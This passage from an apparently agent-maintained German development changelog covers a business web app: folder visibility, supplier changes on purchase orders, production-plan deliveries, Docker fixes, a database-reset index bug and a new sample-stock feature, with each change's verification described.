  - Filter-Helper `_visible_folder_query(user)` = `{$or:[{is_public:true},{created_by:user.id}]}` in `sales.py` und `purchase.py`.
  - Neue PUT-Endpoints für alle 5 Folder-Typen: nur der Ersteller darf umbenennen/Farbe/öffentlich umschalten (403 sonst).
  - DELETE-Endpoints prüfen jetzt zusätzlich Ownership (403 wenn nicht Ersteller).
  - `OrderConfirmation` bekam `folder_id` + `folder_name`; PUT `/api/order-confirmations/{id}` füllt `folder_name` beim Setzen von `folder_id` automatisch aus der `confirmation_folders`-Collection.
  - Migration-Script `scripts/migrate_reset_folders.py` einmalig ausgeführt (Wahl a3): alle bestehenden Ordner in den 5 Collections gelöscht, `folder_id`/`folder_name` auf allen Items geleert.
- **Frontend:**
  - `OrderConfirmationsPage.js` komplett überarbeitet: Filter-Chips (Alle/Ohne/{Ordner}), Ordner-Spalte in der Tabelle mit Zuweisungs-Dropdown, „Neuer Ordner"-Button, Modal mit Checkbox „Ordner öffentlich (für alle User sichtbar)", „öffentlich"-Label an öffentlichen Chips.
  - Bestehende Ordner-Modals in Sales-/Purchase-Inquiries (`InquiryFolderModal.js`, `FolderModal.js`) sowie inline in `SalesQuotesPage.js` und `PurchaseOrdersPage.js` bekamen dieselbe Checkbox.
  - Hooks `useSalesInquiries.js` + `usePurchaseInquiries.js` senden `is_public` im POST-Body und resetten den Wert nach Erstellung.
- **Verifiziert** von testing_agent (100 %, iteration_124.json): 12/12 Backend-Pytests grün (privater Ordner unsichtbar für zweiten User → nach `is_public=true` sichtbar; non-owner PUT/DELETE → 403 auch bei öffentlichen Ordnern; Zuweisung AB→Ordner setzt `folder_name` automatisch; DELETE räumt `folder_id`/`folder_name` auf). Frontend-Flow: Ordner anlegen + zuweisen + filtern + löschen komplett funktional.
- **Code-Review-Notes:** `_visible_folder_query` und Folder-CRUD sind in `sales.py` / `purchase.py` sehr ähnlich – für spätere Konsolidierung als Factory-Helper markiert (nicht blocking).


### Bugfix: DynamicFormRenderer Select-Clear Button – COMPLETED 2026-02
- **Symptom:** Ausgewählte Dropdown-Werte in Verkaufsanfragen ließen sich nicht mehr abwählen.
- **Fix:** In `components/shared/DynamicFormRenderer.js` einen Clear-Button ("X" Icon) neben den `<Select>`-Feldern hinzugefügt, der `setValue(f.key, null, f)` aufruft. Gilt sowohl für Primary- als auch Alternative-Selects.
- **Verifiziert** von testing_agent (iteration_125.json, 100 % Erfolg).

### Bugfix: React Rules of Hooks in DynamicFormRenderer – COMPLETED 2026-02
- **Symptom:** Linter-Warnung "React Hook 'useMemo' is called conditionally". `useMemo` (Zeile 117) und `useEffect` (Zeile 133) standen nach einem early return.
- **Fix:** Alle Hook-Aufrufe (`sortedFields`-useMemo, `multiParentKeys`-useMemo, `visibleFields`-useMemo, Auto-clear-useEffect) vor den early return `if (!template || !template.fields || template.fields.length === 0) return ...` verschoben. `sortedFields` gebt jetzt sicher gegen fehlendes `template` ab (`(template && template.fields) ? template.fields : []`). Zwei ungenutzte `eslint-disable-next-line` Kommentare entfernt.
- **Verifiziert:** Lint clean ("No issues found"), Frontend-Smoke-Test lädt korrekt.



### Bugfix: Wareneingang Soll-Menge = Produktionsplan-Geliefert – COMPLETED 2026-02
- **Symptom:** Im Wareneingang wurde als "Soll-Menge" die ursprüngliche Bestellmenge angezeigt statt der im Produktionsplan eingetragenen `delivered_quantity`.
- **Root Cause:** `GET /api/warehouse/incoming/items` (routes/warehouse.py Zeile 209) verwendete `item.get("quantity", 0)` (Bestellmenge) als `expected_quantity`, obwohl der Docstring bereits „The Soll-Menge is the delivered_quantity from Produktionsplan" versprach. Die Toleranz-Prüfung beim Speichern (Zeile 322) verwendete dagegen bereits korrekt `delivered_quantity` → Anzeige und Berechnung waren inkonsistent.
- **Fix:** `expected_qty = item.get("delivered_quantity") or item.get("quantity", 0) or 0`. Damit wird die im Produktionsplan gespeicherte Geliefert-Menge zur Soll-Menge im Lager; nur wenn im Produktionsplan noch nichts eingetragen ist, fällt sie auf die ursprüngliche Bestellmenge zurück.
- **Verifiziert:** curl `/api/warehouse/incoming/items` → BEST-2026-00004 zeigt Soll=19.500 (delivered_quantity aus Produktionsplan) statt vorher 20.000 (original_order_quantity bleibt separat verfügbar).

### Feature: Lieferantenwechsel bei Einkaufsbestellungen – COMPLETED 2026-02
- **Motivation:** User wollte bei Bestellungen den Lieferanten sowohl auf Bestell-Ebene als auch pro Position ändern können.
- **User-Choices:** Status-Begrenzung: pending/confirmed | Bestell-Ebenen-Wechsel überschreibt alle Positionen | Preise & Lieferzeiten bleiben unverändert.
- **Backend (`models/purchase.py`, `routes/purchase.py`):**
  - `PurchaseOrderUpdate` DTO um `supplier_id` + `supplier_name` erweitert.
  - `PUT /api/purchase-orders/{order_id}`: Erkennt Lieferantenwechsel (Bestell- oder Positionsebene). Wenn Status ∉ {pending, confirmed} → HTTP 400 mit deutscher Meldung. Bei Bestell-Ebene: Header wird gesetzt UND alle Positionen bekommen automatisch supplier_id/supplier_name des neuen Lieferanten. Ein Audit-Log-Eintrag `supplier_change_order` mit alten + neuen Werten, Timestamp und User-E-Mail wird geschrieben.
- **Frontend:**
  - `purchase-order-detail/SupplierInfoCard.js`: "Ändern"-Button (nur sichtbar bei Status pending/confirmed) öffnet Select-Dropdown mit allen Lieferanten. Warnhinweis „Der neue Lieferant wird auch auf allen Positionen gesetzt". Übernehmen/Abbrechen-Buttons.
  - `PurchaseOrderDetailPage.js`: `changeOrderSupplier`-Handler mit Toast-Feedback + Backend-Fehlerdetails.
  - `purchase-order-detail/OrderItemCard.js`: Im Edit-Modus zeigt jede Position ein Lieferant-Dropdown neben Klischeekosten. Im Read-Only-Modus wird der Lieferant zusätzlich in der blauen „Einkaufsinformationen"-Box angezeigt.
- **Verifiziert per curl:** (a) DELIVERED-Order-Wechsel → 400 mit korrekter Meldung; (b) auf `pending` gesetzt → Wechsel erfolgt, Header + Item bekommen neuen supplier_id/name, audit_log wächst um 1 Eintrag mit Action `supplier_change_order`; (c) Reset auf Original-Status erfolgreich. Frontend-Screenshot bestätigt: Card+Blaubox rendern korrekt, Ändern-Button bei DELIVERED verborgen.



### Bugfix + Ausbau: Lieferantenwechsel bei draft-Bestellungen & Mixed-Supplier UX – COMPLETED 2026-02
- **Symptom (Bug):** User meldet, Lieferantenwechsel bei BEST-2026-00007 schlägt fehl. Ursache: Bestellung hatte Status `draft`, mein Guard erlaubte nur `pending`/`confirmed`.
- **Zusätzliche Anforderungen (User-Choices 1a/2a/3a/4b):**
  - 1a: `draft`, `pending`, `confirmed` erlaubt.
  - 2a: Bei gemischten Lieferanten „⚠ Mehrere Lieferanten" mit Positions-Verteilung. Ändern-Button überschreibt weiterhin alle.
  - 3a: Bestell-Ebenen-Wechsel überschreibt weiterhin alle Positionen automatisch.
  - 4b: Produktionsplan splittet Bestellungen mit unterschiedlichen Positions-Lieferanten in separate Zeilen pro Lieferant.
- **Backend (`routes/purchase.py`):**
  - `ALLOWED_SUPPLIER_CHANGE_STATUS = ("draft", "pending", "confirmed")` + Fehler-Message aktualisiert.
  - Neuer Helper `_split_entry_id(entry_id)` parst `{po_id}::{supplier_id}` bzw. reine PO-ID.
  - `GET /production-plan`: Splittet PO in mehrere `ProductionPlanEntry` pro unique Positions-`supplier_id` (Fallback auf Header). Mengen (`quantity`, `total_delivered`) werden pro Lieferant aggregiert. Entry-ID: `{po_id}::{supplier_id}`. Filter `supplier_id` matcht Header ODER `items.supplier_id`.
  - `GET /production-plan/{po_id}/items`, `GET /production-plan/{po_id}/order-items`: Filtern Items bei composite ID auf den jeweiligen Lieferanten.
  - `PUT /production-plan/{entry_id}`: Composite ID wird auf reine PO-ID gemappt (Metadaten wie Notizen/KW gelten für die ganze Bestellung).
  - `PUT /production-plan/{entry_id}/items/{item_index}/delivered-quantity`: `item_index` bei composite ID wird als Index in der GEFILTERTEN Lieferanten-Liste interpretiert und intern auf den realen Index gemappt. Bugfix nebenbei: `ready_for_incoming` wurde vorher fälschlich auf `items[item_index]` statt `items[real_index]` gesetzt.
- **Frontend (`purchase-order-detail/SupplierInfoCard.js`):**
  - `ALLOWED_STATUSES = ['draft', 'pending', 'confirmed']`.
  - Neuer `useMemo` erkennt Mixed-Supplier-Situation über `order.items`.
  - Mixed-Zustand: Amber-Banner „Mehrere Lieferanten" + Liste `{Name — X Position(en)}` pro Lieferant. Ändern-Button bleibt sichtbar (Status vorausgesetzt) und macht die Positionen einheitlich.
- **Verifiziert per curl:** (a) Draft-Order (BEST-2026-00007) akzeptiert Lieferantenwechsel jetzt → 200 + Header + beide Positionen propagiert + audit_log-Eintrag. (b) Mit 2 unterschiedlichen Positions-Lieferanten: `GET /production-plan` liefert 2 Entries mit composite IDs, aggregierten Mengen. (c) Filter `?supplier_id=X` liefert nur passende Split-Zeile. (d) `PUT delivered-quantity` mit composite ID mappt korrekt auf realen Item-Index (nur item[1] `ready_for_incoming=True`, item[0] unberührt). Frontend-Screenshot zeigt Mixed-Banner + Positionsverteilung wie designed.

### Feature: Produktionsplan als Top-Level-Reiter + Teillieferungen – COMPLETED 2026-02

#### Etappe 1 – Sidebar-Reiter
- **Sidebar (`components/Sidebar.js`):** Produktionsplan aus Einkauf-Untermenü entfernt, als eigener Top-Level-Reiter mit Fabrik-Icon (Lucide `Factory`) unter Einkauf platziert.
- **Routing (`App.js`):** `ProtectedRoute`-Wrapper für `/purchase/production-plan` entfernt → jeder eingeloggte User hat vollen Zugriff (auch bearbeiten), unabhängig von `purchase`-Recht.

#### Etappe 2 – Teillieferungen
- **Datenmodell (`models/sales.py`):** `QuoteItem.deliveries: Optional[List[Dict]]` neu. Jede Teillieferung enthält `{id, quantity, delivered_date, notes, created_at, created_by}`. `delivered_quantity` bleibt als Summe erhalten und wird beim Persistieren automatisch neu berechnet.
- **Migration (`scripts/migrate_deliveries.py`):** Konvertiert bestehende `delivered_quantity`-Werte in eine einzelne Teillieferung mit Datum `updated_at` und Notiz „Migriert aus Legacy-delivered_quantity". Idempotent. Ausgeführt: 6 Items migriert.
- **Backend (`routes/purchase.py`):**
  - Helper `_resolve_item_index()` (composite-Entry-ID mapping) und `_sync_item_delivered()` (Auto-Sync `delivered_quantity` + `ready_for_incoming` aus deliveries) neu.
  - Legacy `PUT /production-plan/{entry_id}/items/{item_index}/delivered-quantity` intern auf `deliveries: [{...}]` umgestellt (Backward-Compat für alten Frontend-Code).
  - Neue Endpoints:
    - `GET /production-plan/{entry_id}/items/{item_index}/deliveries` – Liste
    - `POST /.../deliveries` – Hinzufügen (Body: `quantity`, `delivered_date`, `notes?`)
    - `PUT /.../deliveries/{delivery_id}` – Ändern
    - `DELETE /.../deliveries/{delivery_id}` – Löschen
  - Alle Endpoints unterstützen composite entry_id (`{po_id}::{supplier_id}`) und mappen `item_index` korrekt auf die reale Positions-Nummer.
- **Frontend:**
  - Neue Komponente `production/DeliveriesSection.js`: Liste mit Menge + Datum + KW + Notiz, +Button zum Hinzufügen, Pencil/Trash pro Zeile, Inline-Bearbeiten. Zeigt Summe/Rest/Prozent. Nutzt `useConfirm` (Emergent-Sandbox-safe) statt `window.confirm`.
  - `ProductionPlanItemDetails.js`: einzelnes „Geliefert"-Input entfernt und durch `<DeliveriesSection>` ersetzt. `saveDeliveredQuantity`-Prop entfernt.
- **Verifiziert per curl + Screenshot:** POST+PUT+DELETE arbeiten, Auto-Sync stimmt (20.500 → 20.000 nach Delete). Frontend zeigt Teillieferungen 1+2 mit Menge, Datum, KW, Notiz, Summe „8.000/10.000", Rest „2.000 Stk offen · 80% erreicht" und Toast-Feedback.


### Feature: Toleranz-Aktionen in Produktionsplan verschieben (Etappe 3) – COMPLETED 2026-02
- **User-Choices:** F3.1 = Mail an Kunde + Nachproduktion + KW verschieben. F3.2 b = nur die bestehende Kunden-Mail. F3.3 c = Wareneingang zeigt nur Anzeige/Status, Aktionen ausschließlich in Produktionsplan. F3.4 c = "KW verschieben" und "An Logistik senden" bleiben in beiden.
- **Neue Komponenten (`frontend/src/components/warehouse/deviation/`):**
  - `DeviationEmailModal.js`: standalone Editor mit Bearbeiten/Vorschau-Tabs, DE/EN/TR-Sprachumschalter, ruft `/warehouse/incoming/deviation-email-preview` und `/send-deviation-email` auf. Nutzt `dompurify` für sichere HTML-Vorschau.
  - `ReorderAndShiftModals.js`: `ReorderModal` (mit vorbefüllter Fehlmenge und Ziel-KW = aktuelle KW + 2) und `ShiftWeekModal` (Ziel-KW/Jahr + optionaler Grund).
  - `DeviationActionsBar.js`: Wrapper-Leiste, zeigt Ist-Menge + Toleranz-Badge + 3 Buttons. Client-seitiges `computeTolerance()` mit ±5% Threshold. Buttons erscheinen nur bei tatsächlicher Abweichung (Mail/Nachproduktion); KW-Shift immer sichtbar (F3.4 c).
- **Backend (`routes/purchase.py`):**
  - `GET /production-plan/{entry_id}/order-items` liefert jetzt Wrapper `{items:[…], customer:{id,name,email}}` – Customer-E-Mail wird für die Downstream-Deviation-Mail aufgelöst (bevorzugt `type=order_confirmation`, Fallback `invoice`, dann Legacy-Felder).
  - `GET /production-plan/{entry_id}/items` und `/order-items` markieren jede Position mit `_real_index` = echter Index in der raw PO items[]-Liste. Damit können Deviation-Endpoints (Reorder, Deviation-Mail) den korrekten Positions-Index adressieren, auch bei composite entry_ids (`{poId}::{supplierId}`).
- **Frontend (`ProductionPlanItemDetails.js`):**
  - Neue Prop-Weitergabe von `customer` an `ItemCard`. `orderId` aus `entryId.split('::')[0]`, `realIndex` aus `item._real_index`.
  - `<DeviationActionsBar>` wird nach `<DeliveriesSection>` gerendert und mit normalisiertem Item versorgt (`expected_quantity` = `delivered_quantity`, `delivered_quantity` = `received_quantity` aus Wareneingang).
- **Frontend (`WarenEingangTab.js`):**
  - „E-Mail an Kunde" und „Nachproduktion" Buttons entfernt (nur „KW verschieben" bleibt in der Aktionen-Spalte).
  - Kompletter Email-Modal-Block (≈ 110 Zeilen) und Reorder-Modal-Block (≈ 30 Zeilen) entfernt.
  - Toleranz-Badge und Ist-Menge-Input bleiben als Statusanzeige gem. F3.3 c. „An Logistik senden" (F3.4 c) bleibt unverändert.
- **Verifiziert per curl + Screenshot:**
  - Vor received_quantity: nur „KW verschieben"-Button sichtbar in Produktionsplan.
  - Nach POST `/warehouse/incoming/receive` mit 22.000 (Soll 25.000, –12%): Toleranz-Badge „–12%", alle 3 Buttons sichtbar. Alle 3 Modals öffnen korrekt mit vorbefüllten Feldern.
  - Im Wareneingang keine Email/Nachprod-Buttons mehr (Zähler: 0/0), „KW verschieben" (2) und „An Logistik" (1) bleiben. Toleranz-Badge „–12%" wird weiterhin als Status angezeigt.


### Feature: Produktionsplan-Refactor (KW-Split + Wording + Rest-Modal) – COMPLETED 2026-02
- **User-Choices:** Wording „Teillieferung → Lieferung"; Datum → KW/Jahr; Ist-Menge raus (Toleranz nur noch auf Bestellmenge vs. Summe der Lieferungen); F1c+d = Menge „5.000 / 10.000", Geliefert = Lieferungs-Menge dieser KW; F2a = Rest-Zeile in delivery_week; F3a = Bestellung ohne Lieferung wird als „Offen 10.000" gezeigt; F4a = ausklappen zeigt alle Lieferungen; F5a = Mini-Modal an Rest-Zeile; F6a = KW+Jahr-Zahleneingaben.
- **Backend (`routes/purchase.py`, `models/purchase.py`):**
  - `ProductionPlanEntry` um `quantity_in_kw: int` und `is_remainder: bool` erweitert.
  - `GET /production-plan` komplett neu: Buckets pro (KW, Jahr) aus den `delivered_date`-Werten aller Lieferungen der Positions-Gruppe. Rest-Zeile automatisch in der PO `delivery_week`, wenn Summe Lieferungen < Bestellmenge oder noch keine Lieferung vorhanden. Composite-Entry-ID um KW-Suffix erweitert: `{poId}::{supplierId}::{kw}-{year}` bzw. `::rest`. Post-Filter auf `week`/`year` (DB-Level-Filter entfernt, damit Lieferungen in beliebige KWs verschoben werden können, unabhängig vom PO-`delivery_week`).
  - `_split_entry_id` toleriert jetzt 3-Segment-IDs (KW-Suffix wird für CRUD-Endpoints ignoriert).
- **Frontend:**
  - `DeliveriesSection.js`: „Teillieferung" → „Lieferung" überall. Datum-Picker durch KW+Jahr-Zahleneingaben ersetzt (Frontend rechnet auf Montag der KW um). Neuer „Rest in KW eintragen (X)"-Button + Mini-Modal, das eine Lieferung mit der Restmenge in gewählter KW anlegt.
  - `DeviationActionsBar.js`: Ist-Menge-Zeile entfernt. Toleranz-Berechnung nun `Bestellmenge (expected_quantity) vs. Summe der Lieferungen (delivered_quantity)`. `ProductionPlanItemDetails.js` mappt `expected = item.quantity`, `delivered = Σ item.deliveries.quantity`.
  - `ProductionPlanRow.js`: Menge-Spalte zeigt „X von Y" (KW-Menge / Bestellmenge); Geliefert-Spalte zeigt die KW-Menge oder „⏳ Offener Rest" Badge für Rest-Zeilen.
- **Verifiziert per curl + Screenshot:**
  - BEST-2026-00007 erzeugt mehrere Einträge: KW 32 (17.000), KW 35 (8.000), Rest-Zeile in KW 34 (10.000).
  - Frontend zeigt „Lieferung 1..N" mit „KW 32/2026" statt Datum; Rest-Modal öffnet mit vorbelegter Rest-Menge und KW/Jahr-Feldern; DeviationActionsBar zeigt „+150%" / „−50%" basierend auf Bestellmenge vs. Summe Lieferungen, ohne Ist-Menge.

### Feature: Mehrfachauswahl im Ersteller-Filter (5 Listen) – COMPLETED 2026-08-06
- **Problem:** Der Ersteller-Filter war ein Single-Select-Dropdown („Alle" oder genau ein Benutzer). Gewünscht: mehrere Ersteller gleichzeitig auswählbar.
- **Neue gemeinsame Komponente `frontend/src/components/shared/CreatorFilter.js`:**
  - `CreatorFilter` – shadcn `DropdownMenu` mit `DropdownMenuCheckboxItem`; `onSelect={(e) => e.preventDefault()}` hält das Menü beim Anklicken offen (Mehrfachauswahl ohne Neuöffnen).
  - `getDefaultCreatorFilters()` – liest `localStorage.user.id` und liefert `[id]`, damit jede Liste weiterhin mit „nur ich" startet.
  - `matchesCreatorFilter(creatorFilters, createdBy)` – leeres Array = alle anzeigen.
  - `getUserLabel(user)` – einheitliche Beschriftung (Vor-/Nachname, sonst E-Mail).
- **Eingebunden in 5 Listen** (jeweils mit eigener `data-testid`):
  - Verkauf/Anfragen `inquiry-creator-filter` (`salesinquiry/InquiryListView.js`, `useSalesInquiries.js`, `SalesInquiriesPage.js`)
  - Verkauf/Angebote `quote-creator-filter` (`SalesQuotesPage.js`)
  - Verkauf/Auftragsbestätigungen `confirmation-creator-filter` (`OrderConfirmationsPage.js`)
  - Einkauf/Anfragen `purchase-inquiry-creator-filter` (`purchase-inquiries/InquiryFilterBar.js`, `usePurchaseInquiries.js`, `PurchaseInquiriesPage.js`)
  - Einkauf/Bestellungen `purchase-order-creator-filter` (`PurchaseOrdersPage.js`)
- **Zusätzlicher Fund + Fix:** `routes/warehouse.py:709` schrieb `created_by: current_user.email` statt `current_user.id`, wodurch dort erzeugte Bestellungen im Ersteller-Filter nie matchten. Korrigiert; idempotente Migration `backend/scripts/migrate_fix_purchase_order_created_by.py` (E-Mail → `user.id`) für Altbestände hinzugefügt.
- **Verifikation:** `npx craco build` → „Compiled successfully" (ESLint 9 ist im Projekt ohne `eslint.config.js` nicht nutzbar, daher Build als Lint-Ersatz).

### Bugfix: Produktionsplan zeigt neue Lieferung erst nach manuellem Aktualisieren – COMPLETED 2026-08-06
- **Problem:** Nach dem Anlegen einer Lieferung blieb die Mengen-Spalte unverändert, bis die Seite neu geladen wurde.
- **Root-Cause:** `DeliveriesSection` ruft nach dem Speichern `onChange?.()` auf – die Prop wurde von `ProductionPlanItemDetails` nie durchgereicht. Der Optional-Chaining-Aufruf schluckte das stillschweigend.
- **Fix:**
  - `production/ProductionPlanItemDetails.js`: `onChange={() => onDeliveriesChanged?.(entryId)}` an `DeliveriesSection`; Prop durch `ProductionPlanTable.js` und `ProductionPlanRow.js` durchgereicht.
  - `ProductionPlanPage.js`: `fetchProductionPlan({ quiet })` unterdrückt den Ladespinner beim Hintergrund-Refresh; neuer `handleDeliveriesChanged(entryId)` verwirft die gecachten Positionen aller Geschwister-Zeilen derselben Bestellung (gleicher `{poId}::{supplierId}`-Präfix, da sich die KW-Buckets neu verteilen) und lädt Plan + Positionen parallel neu.
- **Nebenbefund:** `notes: entry.notes` aus `startEdit`/`editForm` entfernt – `order.notes` steht auf dem Bestell-PDF und geht per Mail an den Lieferanten, war also kein internes Notizfeld.

### Feature: Lieferungs-Notiz für das Lager + Aufräumen der Aktionen-Spalte – COMPLETED 2026-08-06
- **Ausgangslage:** Im Produktionsplan konnte pro Lieferung bereits eine Notiz erfasst werden, sie war im Wareneingang aber nirgends sichtbar.
- **Backend (`routes/warehouse.py`):** Neuer Helper `build_delivery_notes(item)` liefert `[{delivery_id, week, year, quantity, note, delivered_date}]`, nach Datum sortiert; leere Notizen und der automatisch gesetzte Text `AUTO_DELIVERY_NOTE = "Rest in KW eintragen"` werden übersprungen. `GET /warehouse/incoming/items` gibt das Feld `delivery_notes` mit aus.
- **Frontend (`warehouse/WarenEingangTab.js`):** Komponente `DeliveryNotes` (amber Block, `StickyNote`-Icon) in der Produkt-Zelle, `data-testid="delivery-notes-${order_id}-${item_index}"`.
- **Aktionen-Spalte entfernt:** Nach Prüfung enthielt sie nur noch „KW verschieben". Spalte, Modal, vier State-Variablen, der `shiftItem`-Handler und die Icons `ArrowRightLeft`/`MailCheck`/`Mail` entfernt; `colSpan` 9 → 8. Der Endpunkt `PUT /warehouse/incoming/shift-item` bleibt bestehen, weil der Produktionsplan ihn weiterhin nutzt.

### Bugfix: Teillieferung ließ die Bestellung doppelt im Produktionsplan erscheinen – COMPLETED 2026-08-06
- **Symptom:** Nach Eintragen einer Teilmenge stand dieselbe Bestellung zweimal in der Liste – einmal mit oranger (Rest-Zeile) und einmal mit schwarzer Menge.
- **Root-Cause (`routes/purchase.py`, ~Z. 998):** Die Rest-Zeile wurde unbedingt in `calc_week` angelegt. Liegt die Teillieferung in derselben KW wie die geplante Lieferwoche, existiert dort bereits ein KW-Bucket – beide Zeilen kollidieren in derselben Woche.
- **Fix:** Rest-Zeile nur noch anlegen, wenn in `(calc_week, calc_year)` noch kein Bucket existiert:
  `if (rest > 0 or total_delivered_sum == 0) and (calc_week, calc_year) not in kw_buckets:`
- **Verifikation:** An den Echtdaten von 8 auf 5 Zeilen reduziert (BEST-2026-00005 nur noch einmal). Zusätzlich Regressionstest in der Wegwerf-DB `wawi_regtest` mit drei Fällen: (a) Bestellung ganz ohne Lieferung → Rest-Zeile bleibt, (b) Lieferung in anderer KW als geplant → Rest-Zeile in der geplanten KW bleibt zusätzlich erhalten, (c) Teillieferung in der geplanten KW → genau eine Zeile.

### Infrastruktur: Docker-Setup wieder lauffähig – COMPLETED 2026-08-06
- **Problem:** `docker compose up --build` scheiterte an zwei veralteten Stellen in den Dockerfiles.
- **`backend/Dockerfile`:** `python:3.11-slim` zeigt inzwischen auf Debian 13 (trixie); dort wurde das Übergangspaket `libgdk-pixbuf2.0-0` entfernt → `E: Package has no installation candidate`. Auf den echten Paketnamen `libgdk-pixbuf-2.0-0` umgestellt (existiert auch in bookworm).
- **`frontend/Dockerfile`:** `node:18-alpine` → `node:20-alpine`, weil `react-router-dom@7` `engines.node >= 20` verlangt und `yarn install --frozen-lockfile` sonst mit „Found incompatible module" abbricht.
- **`docker-compose.yml`:** Port-Mapping des Frontends auf `3000:3000` korrigiert – nginx lauscht laut `frontend/nginx.conf` auf 3000, nicht auf 80.
- **`.dockerignore` je Build-Kontext angelegt** (`backend/`, `frontend/`): Docker liest die Datei aus dem Build-Kontext, nicht aus dem Repo-Root. Ohne sie wanderten `.venv` (340 MB) bzw. `node_modules` (436 MB) ins Image; beim Frontend hätte das `COPY . .` nach `yarn install` zusätzlich die Linux-Module durch Windows-Module ersetzt.
- **Bekannt und ungefixt:** `frontend/nginx.conf` proxyt `/api/` auf `http://127.0.0.1:8001` – im Container läuft dort kein Backend, der Pfad liefert 502. Nicht kritisch, weil `REACT_APP_BACKEND_URL=http://localhost:8001` ins Bundle gebacken wird und der Browser das Backend direkt anspricht. Für den Compose-Betrieb müsste es `http://backend:8001` heißen.
- **Verifikation:** Alle drei Container healthy; `/health` = `{"status":"healthy","version":"2.1"}`; Login + 9 geschützte Endpunkte (`/users`, `/dashboard`, `/customers`, `/suppliers`, `/articles`, `/purchase-orders`, `/production-plan`, `/warehouse/incoming/items`, `/invoices`) alle HTTP 200; WeasyPrint 66.0 erzeugt im Container ein PDF.

### Bugfix: Datenbank-Reset schlug fehl (obsolete Unique-Indizes) – COMPLETED 2026-08-06
- **Symptom:** Einstellungen → Datenbank → Reset meldete nur „Fehler". Backend warf HTTP 500 mit
  `E11000 duplicate key error collection: business_central.articles index: sku_1 dup key: { sku: null }`.
- **Root-Cause:** `mongodb/init/init-business-central.js` legte zwei Unique-Indizes auf Feldern an, die es im Datenmodell nicht (mehr) gibt:
  - `articles.sku` – `sku` kommt in `models/`, `routes/`, `services/` **null mal** vor.
  - `stock.{article_id, variant_sku}` – das Feld heißt in `models/article.py:134` `variant_id`.
  Fehlt ein Feld, steht dort `null`, und ein Unique-Index erlaubt `null` nur **einmal**. Folge: In der Collection konnte nur ein einziger Datensatz existieren – der Reset legt fünf Beispiel-Artikel an und scheiterte am zweiten. Das betraf nicht nur den Reset, sondern auch das normale Anlegen eines zweiten Artikels bzw. eines zweiten Bestandssatzes pro Artikel.
- **Fix 1 – Indizes (`mongodb/init/init-business-central.js`):** `articles.sku`-Index ersatzlos entfernt, `stock`-Index auf `{article_id, variant_id}` korrigiert. Beide Stellen kommentiert. Der Code passt zu der Unique-Regel: Varianten-IDs werden immer gesetzt (`routes/articles.py:191`) und `create_stock_movement` sucht den Satz vor dem Anlegen (`routes/articles.py:280`).
- **Fix 2 – Reset abgesichert (`routes/settings.py`):**
  - Neuer Helper `find_broken_unique_indexes(db)` + `INDEX_CHECKED_COLLECTIONS` (articles, customers, suppliers, stock): meldet Unique-Indizes, deren Key-Felder nicht in `model_fields` des zugehörigen Pydantic-Modells stehen. `sparse`- und `partialFilterExpression`-Indizes werden übersprungen, weil die mehrere Dokumente ohne das Feld zulassen.
  - `reset_database` prüft das **vor** dem Löschen und bricht mit HTTP 409 ab, ohne etwas anzufassen. Ein echter atomarer Reset bräuchte Transaktionen und damit ein Replica Set – bewusst nicht eingeführt.
  - Bei `seed_data=false` blockiert der Befund nicht, wird der Meldung aber angehängt.
  - Das Säen liegt jetzt in `try/except` und liefert im Fehlerfall den echten DB-Fehler plus den Hinweis, dass die DB unvollständig ist. Vorher endete jede Exception als nacktes „Internal Server Error", weshalb `DatabaseSettingsPage.js:35` nichts anzuzeigen hatte.
- **Fix 3 – Löschliste vervollständigt:** `confirmation_folders`, `stock_movements`, `customer_history` und `inquiry_translations` werden aktiv vom Code genutzt, fehlten aber in `collections_to_clear` und überlebten jeden Reset als Waisen.
- **Verifikation:**
  - Gegen die kaputte DB: HTTP 409, beide Indizes namentlich in der Meldung, Bestand vorher/nachher unverändert (5 Kunden / 5 Lieferanten / 1 Artikel).
  - Nach Neuanlage des Mongo-Volumes: `articles` ohne `sku_1`, `stock` mit `article_id_1_variant_id_1`.
  - Reset mit Beispieldaten → „5 Kunden, 5 Lieferanten, 5 Artikel und 10 Material-Typen"; zweiter Lauf löscht 15 und sät neu; Reset ohne Beispieldaten leert alles, `users` und Einstellungen bleiben erhalten.


### Feature: Musterlager unter Stammdaten → Muster – COMPLETED 2026-08-09
- **Anforderung:** Musterexemplare, die dem Kunden gezeigt oder zugeschickt werden, brauchten einen eigenen Ort. Sie kommen physisch aus dem Wareneingang (z. B. 100 Stk. einer Lieferung zurückbehalten), der Versand an den Kunden passiert offline – im System soll nur die Menge abgebucht werden. „Muster" existierte bisher nur als Split-Grund in der Logistik (`routes/logistics.py:409`) ohne jede Wirkung.
- **Abgestimmte Entscheidungen:**
  1. Die Ist-Menge im Wareneingang bleibt unverändert (die Toleranzprüfung soll die *gelieferte* Menge bewerten); abgezogen wird erst beim Versand an die Logistik.
  2. Ein Eintrag je Artikel/Variante – Mengen addieren sich, jede Buchung landet als Bewegung in der Historie.
  3. Rechte über die bestehende `can_view_master_data` (kein neues Permission-Feld, keine Änderung an `EmployeesPage.js`).
- **Backend:**
  - `models/sample.py` (neu): `SampleArticle` (Collection `sample_articles`, Spezifikations-Snapshot + `property_hash` + `quantity` + `location`/`notes` + aufgelöster `template_name` für den Produktart-Filter), `SampleMovement` (Collection `sample_movements`, mit `quantity_after` und Herkunft/Ziel), `SampleArticleUpdate`, `SampleMovementCreate`, `SampleFromIncomingCreate`. Enum `SampleMovementType` (`in`/`out`/`correction`) in `models/enums.py`.
  - `routes/samples.py` (neu): `POST /samples/from-incoming`, `GET /samples`, `GET|PATCH|DELETE /samples/{id}`, `GET|POST /samples/{id}/movements`. Gruppierung über `generate_variant_property_hash(item)` aus `routes/helpers/variants.py` – derselbe Fingerprint wie die Varianten-Duplikatserkennung, also inklusive `template_values`. `DELETE` ist admin-only und räumt die Bewegungen mit weg. Literaler Pfad `from-incoming` bewusst vor `/{sample_id}` deklariert.
  - Guards in `from-incoming`: Menge ≤ 0 → 400; Position bereits `sent_to_logistics` → 400 (sonst wäre das Packing-Item schon erzeugt und die Menge inkonsistent); Menge > `received_quantity − sample_quantity` → 400 mit Restmenge.
  - `routes/warehouse.py`: `get_incoming_items` liefert zusätzlich `sample_quantity` und `variant_id`. `send_to_logistics` rechnet `net_qty = received_quantity − sample_quantity` und schreibt das in `quantity_production`/`quantity_packed` (Neuanlage *und* Update-Zweig); ist alles als Muster gebucht, wird die Position mit `error: "Gesamte Menge als Muster gebucht"` übersprungen.
  - `routes/settings.py`: `sample_articles` + `sample_movements` in `collections_to_clear`. Keine Migration nötig – `sample_quantity` fehlt auf Altbeständen und wird durchgängig mit `or 0` / `$inc` behandelt.
- **Frontend:**
